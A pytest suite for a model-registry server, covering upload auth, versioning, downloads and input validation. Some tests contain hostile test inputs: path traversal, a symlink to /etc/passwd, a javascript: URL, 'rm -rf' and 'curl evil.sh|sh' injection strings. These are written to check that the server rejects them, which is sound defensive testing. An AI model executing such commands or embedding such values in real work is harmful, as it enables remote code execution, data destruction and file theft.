"""Registry server + publisher: upload, versioning, download, access control."""
from __future__ import annotations

import io
import json
import tarfile
import zipfile

import pytest
from fastapi.testclient import TestClient

from registry_server.app import create_app
from tools import publish

TOKEN = "s3cret"
AUTH = {"Authorization": f"Bearer {TOKEN}"}
SHA_A, SHA_B, SHA_C = "a" * 40, "b" * 40, "ab" + "c" * 38


def archive(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def model_files(stl: bytes = b"solid a") -> dict[str, bytes]:
    manifest = {
        "bracket": {"stl": "bracket.stl", "step": "bracket.step", "bbox_mm": [1, 2, 3],
                    "volume_cm3": 1.0},
        "sketch:drill": {"svg": "sketches/drill.svg", "dxf": "sketches/drill.dxf",
                         "bbox_mm": [1, 2], "area_cm2": 0.02},
    }
    return {
        "manifest.json": json.dumps(manifest).encode(),
        "bracket.stl": stl, "bracket.step": b"ISO-10303-21;",
        "sketches/drill.svg": b"<svg/>", "sketches/drill.dxf": b"0",
        "viewer/bracket.json": b"{}", "viewer/assembly.json": b"{}",
        "renders/demo_iso.png": b"\x89PNG", "renders/demo.png": b"\x89PNG",
    }


@pytest.fixture
def client(tmp_path):
    return TestClient(create_app(tmp_path, token=TOKEN))


def put(client, model="demo", sha=SHA_A, files=None, headers=AUTH, **meta):
    return client.put(f"/api/models/{model}/versions/{sha}", params=meta, headers=headers,
                      content=archive(files or model_files()))


def test_upload_requires_token(client):
    assert put(client, headers={}).status_code == 401
    assert put(client, headers={"Authorization": "Bearer nope"}).status_code == 401
    assert client.delete(f"/api/models/demo/versions/{SHA_A}").status_code == 401
    assert client.get("/api/models").json()["models"] == []


def test_uploads_disabled_without_configured_token(tmp_path):
    c = TestClient(create_app(tmp_path, token=""))
    assert put(c, headers={"Authorization": "Bearer "}).status_code == 503


def test_version_is_tagged_by_full_commit(client):
    assert put(client, sha="abc1234").status_code == 422
    assert put(client, model="../etc").status_code in (404, 422)
    assert put(client, model="Bad-Name").status_code == 422


def test_upload_then_browse_and_download(client):
    r = put(client, ref="main", message="demo: first", repo="me/repo")
    assert r.status_code == 200, r.text
    assert r.json()["url"] == f"/m/demo/{SHA_A}"

    (m,) = client.get("/api/models").json()["models"]
    assert m["name"] == "demo" and m["versions"] == 1
    assert m["latest"]["commit"] == SHA_A
    assert m["latest"]["parts"] == ["bracket"] and m["latest"]["sketches"] == ["drill"]
    assert m["latest"]["thumbnail"] == "renders/demo_iso.png"

    v = client.get(f"/api/models/demo/versions/{SHA_A}").json()
    assert v["ref"] == "main" and v["message"] == "demo: first" and v["repo"] == "me/repo"
    assert v["scenes"] == ["assembly", "bracket"]  # assembly first
    assert {"path": "bracket.stl", "size": 7} in v["files"]
    assert v["parts"] == {"bracket": {"stl": "bracket.stl", "step": "bracket.step",
                                      "bbox_mm": [1.0, 2.0, 3.0], "volume_cm3": 1.0}}
    assert v["sketches"]["drill"]["dxf"] == "sketches/drill.dxf"
    assert v["pr"] is None and v["uploaded_at"].endswith("Z")

    f = client.get(f"/files/demo/{SHA_A}/bracket.stl")
    assert f.content == b"solid a" and f.headers["cache-control"] == "no-cache"
    assert f.headers["x-content-type-options"] == "nosniff"
    assert f.headers["content-security-policy"] == "sandbox"
    assert f.headers["etag"]
    assert client.head(f"/files/demo/{SHA_A}/bracket.stl").status_code == 200
    assert f.headers["access-control-allow-origin"] == "*"
    d = client.get(f"/files/demo/{SHA_A}/bracket.stl?download=1")
    assert 'filename="demo-bracket.stl"' in d.headers["content-disposition"]
    assert client.get(f"/files/demo/{SHA_A}/sketches/drill.dxf").status_code == 200
    assert client.get(f"/files/demo/{SHA_A}/nope.stl").status_code == 404

    z = zipfile.ZipFile(io.BytesIO(client.get(f"/files/demo/{SHA_A}.zip").content))
    names = set(z.namelist())
    assert {"demo/bracket.stl", "demo/bracket.step", "demo/sketches/drill.dxf"} <= names
    assert not any(n.startswith("demo/viewer/") for n in names)  # viewer data is not a deliverable


def test_versions_latest_prefix_and_tag(client):
    put(client, sha=SHA_A, ref="main", files=model_files(b"A"))
    put(client, sha=SHA_B, ref="model/demo-change", pr="7", files=model_files(b"B"))
    put(client, sha=SHA_C, ref="main", tag="v1.0.0", files=model_files(b"C"))

    lst = client.get("/api/models/demo").json()
    assert {v["commit"] for v in lst["versions"]} == {SHA_A, SHA_B, SHA_C}
    assert lst["latest"] in (SHA_A, SHA_C)

    # a PR build never becomes "latest" while a default-branch build exists
    put(client, sha=SHA_B, ref="model/demo-change", pr="7", files=model_files(b"B2"))
    assert client.get("/files/demo/latest/bracket.stl").content in (b"A", b"C")
    assert "no-cache" in client.get("/files/demo/latest/bracket.stl").headers["cache-control"]
    # re-publishing a commit replaces it rather than adding a version
    assert len(client.get("/api/models/demo").json()["versions"]) == 3
    assert client.get(f"/files/demo/{SHA_B}/bracket.stl").content == b"B2"

    assert client.get("/files/demo/bbbbbbb/bracket.stl").content == b"B2"   # sha prefix
    assert client.get("/files/demo/v1.0.0/bracket.stl").content == b"C"     # tag alias
    assert client.get("/files/demo/abcdef0/bracket.stl").status_code == 404
    assert client.get("/api/models/demo/versions/zzz").status_code == 404

    by_commit = client.get("/api/models", params={"commit": SHA_B}).json()["models"]
    assert [m["latest"]["commit"] for m in by_commit] == [SHA_B]


def test_delete_version(client):
    put(client)
    assert client.delete(f"/api/models/demo/versions/{SHA_A}", headers=AUTH).status_code == 200
    assert client.get("/api/models/demo").status_code == 404
    assert client.get("/api/models").json()["models"] == []


def test_rejects_hostile_archives(client, tmp_path):
    assert put(client, files={"../../evil.txt": b"x"}).status_code == 422
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        link = tarfile.TarInfo("link")
        link.type, link.linkname = tarfile.SYMTYPE, "/etc/passwd"
        tar.addfile(link)
    r = client.put(f"/api/models/demo/versions/{SHA_A}", headers=AUTH, content=buf.getvalue())
    assert r.status_code == 422
    assert client.put(f"/api/models/demo/versions/{SHA_A}", headers=AUTH,
                      content=b"not a tarball").status_code == 422
    assert client.get("/api/models").json()["models"] == []
    # absolute member names are made relative to the version directory, never honoured
    assert put(client, files={"/abs.txt": b"x"}).status_code == 200
    assert client.get(f"/files/demo/{SHA_A}/abs.txt").content == b"x"
    assert not list(tmp_path.rglob("evil.txt")) and not list(tmp_path.rglob(".upload-*"))


def test_file_path_cannot_escape_version(client, tmp_path):
    put(client)
    (tmp_path / "secret.txt").write_text("x")
    assert client.get(f"/files/demo/{SHA_A}/%2e%2e/meta.json").status_code == 404
    assert client.get(f"/files/demo/{SHA_A}/..%2f..%2f..%2f..%2fsecret.txt").status_code == 404


def test_frontend_routes(client):
    for path in ("/", "/m/demo", f"/m/demo/{SHA_A}"):
        r = client.get(path)
        assert r.status_code == 200 and "app.js" in r.text
    assert client.get("/static/app.js").status_code == 200
    assert client.get("/healthz").json() == {"ok": True}


def test_publish_packs_exports_and_renders(tmp_path, client):
    exports, renders = tmp_path / "exports", tmp_path / "renders"
    for rel, data in model_files().items():
        base = renders / "demo" if rel.startswith("renders/") else exports / "demo"
        f = base / rel.removeprefix("renders/")
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_bytes(data)
    payload = publish.pack("demo", exports, renders)
    with tarfile.open(fileobj=io.BytesIO(payload)) as tar:
        assert set(tar.getnames()) == set(model_files())
    with pytest.raises(FileNotFoundError):
        publish.pack("missing", exports, renders)

    r = client.put(f"/api/models/demo/versions/{SHA_A}", headers=AUTH, content=payload)
    assert r.status_code == 200
    assert client.get(f"/files/demo/{SHA_A}/renders/demo_iso.png").status_code == 200


def test_api_is_typed(client):
    """Inputs are validated and every JSON endpoint declares its response model."""
    assert put(client, pr="not-a-number").status_code == 422
    assert put(client, bogus="x").status_code == 422           # unknown query parameter
    bad = model_files() | {"manifest.json": b'{"bracket": {"stl": 1}}'}
    assert put(client, files=bad).status_code == 422
    assert client.get("/api/models").json()["models"] == []    # nothing half-stored
    assert client.get("/api/models", params={"commit": "xyz"}).status_code == 422
    assert put(client, pr="7").status_code == 200
    assert client.get(f"/api/models/demo/versions/{SHA_A}").json()["pr"] == 7

    spec = client.get("/api/openapi.json").json()
    for path, ops in spec["paths"].items():
        for method, op in ops.items():
            if path.startswith("/api/") or path == "/healthz":
                schema = op["responses"]["200"]["content"]["application/json"]["schema"]
                assert "$ref" in schema, f"{method} {path} has no response model"
    upload = spec["paths"]["/api/models/{model}/versions/{commit}"]["put"]
    assert {p["name"] for p in upload["parameters"]} >= {"model", "commit", "ref", "pr", "tag"}
    assert "application/gzip" in upload["requestBody"]["content"]
    assert upload["security"]


def test_latest_follows_commit_order_not_upload_order(client):
    put(client, sha=SHA_A, ref="main", committed_at="2026-01-01T10:00:00Z", files=model_files(b"old"))
    put(client, sha=SHA_B, ref="main", committed_at="2026-02-01T10:00:00Z", files=model_files(b"new"))
    assert client.get("/files/demo/latest/bracket.stl").content == b"new"
    # CI re-run of the older commit: uploaded last, still not the latest
    put(client, sha=SHA_A, ref="main", committed_at="2026-01-01T10:00:00Z", files=model_files(b"old"))
    assert client.get("/files/demo/latest/bracket.stl").content == b"new"
    assert client.get("/api/models/demo").json()["latest"] == SHA_B
    assert [v["commit"] for v in client.get("/api/models/demo").json()["versions"]] == [SHA_B, SHA_A]


def test_tag_survives_rerun_and_can_move(client):
    put(client, sha=SHA_A, tag="v1.0.0", files=model_files(b"A"))
    put(client, sha=SHA_A, ref="main", files=model_files(b"A"))          # branch build re-run
    assert client.get("/files/demo/v1.0.0/bracket.stl").content == b"A"
    put(client, sha=SHA_B, tag="v1.0.0", files=model_files(b"B"))         # tag re-pushed elsewhere
    assert client.get("/files/demo/v1.0.0/bracket.stl").content == b"B"
    assert client.get(f"/api/models/demo/versions/{SHA_A}").json()["tag"] is None
    assert client.get("/files/demo/v1.0.0.zip").status_code == 200


def test_republished_commit_is_not_served_stale(client):
    put(client, files=model_files(b"first"))
    first = client.get(f"/files/demo/{SHA_A}/bracket.stl")
    put(client, files=model_files(b"second build"))
    second = client.get(f"/files/demo/{SHA_A}/bracket.stl")
    assert second.content == b"second build"
    assert "immutable" not in second.headers["cache-control"]
    assert first.headers["etag"] != second.headers["etag"]


def test_upload_metadata_cannot_carry_scripts_or_shell(client):
    assert put(client, run_url="javascript:alert(1)").status_code == 422
    assert put(client, run_url="http://insecure.example/run").status_code == 422
    assert put(client, repo="not a repo").status_code == 422
    assert put(client, tag="v1; rm -rf").status_code == 422
    evil = "x; curl evil.sh|sh #"
    manifest = {evil: {"stl": "a.stl", "step": "a.step", "bbox_mm": [1, 1, 1], "volume_cm3": 1}}
    assert put(client, files={"manifest.json": json.dumps(manifest).encode(),
                              "a.stl": b"x"}).status_code == 422
    assert put(client, files={"a b;c.stl": b"x"}).status_code == 422
    assert put(client, files={".hidden/x.stl": b"x"}).status_code == 422
    assert client.get("/api/models").json()["models"] == []
    assert put(client, run_url="https://github.com/me/repo/actions/runs/1").status_code == 200


def test_bad_requests_and_corrupt_data_do_not_500(client, tmp_path):
    put(client, sha=SHA_A)
    put(client, sha=SHA_B)
    assert client.get(f"/files/demo/{SHA_A}/%00").status_code == 404
    assert client.get(f"/files/demo/{SHA_A}/" + "a" * 5000).status_code == 404
    (tmp_path / "models" / "demo" / SHA_B / "meta.json").write_text("{ truncated")
    listed = client.get("/api/models/demo")
    assert listed.status_code == 200
    assert [v["commit"] for v in listed.json()["versions"]] == [SHA_A]
    assert client.get("/api/models").status_code == 200


def test_interrupted_uploads_are_swept_at_startup(tmp_path):
    leftover = tmp_path / "models" / "demo" / ".upload-abc"
    leftover.mkdir(parents=True)
    create_app(tmp_path, token=TOKEN)
    assert not leftover.exists()
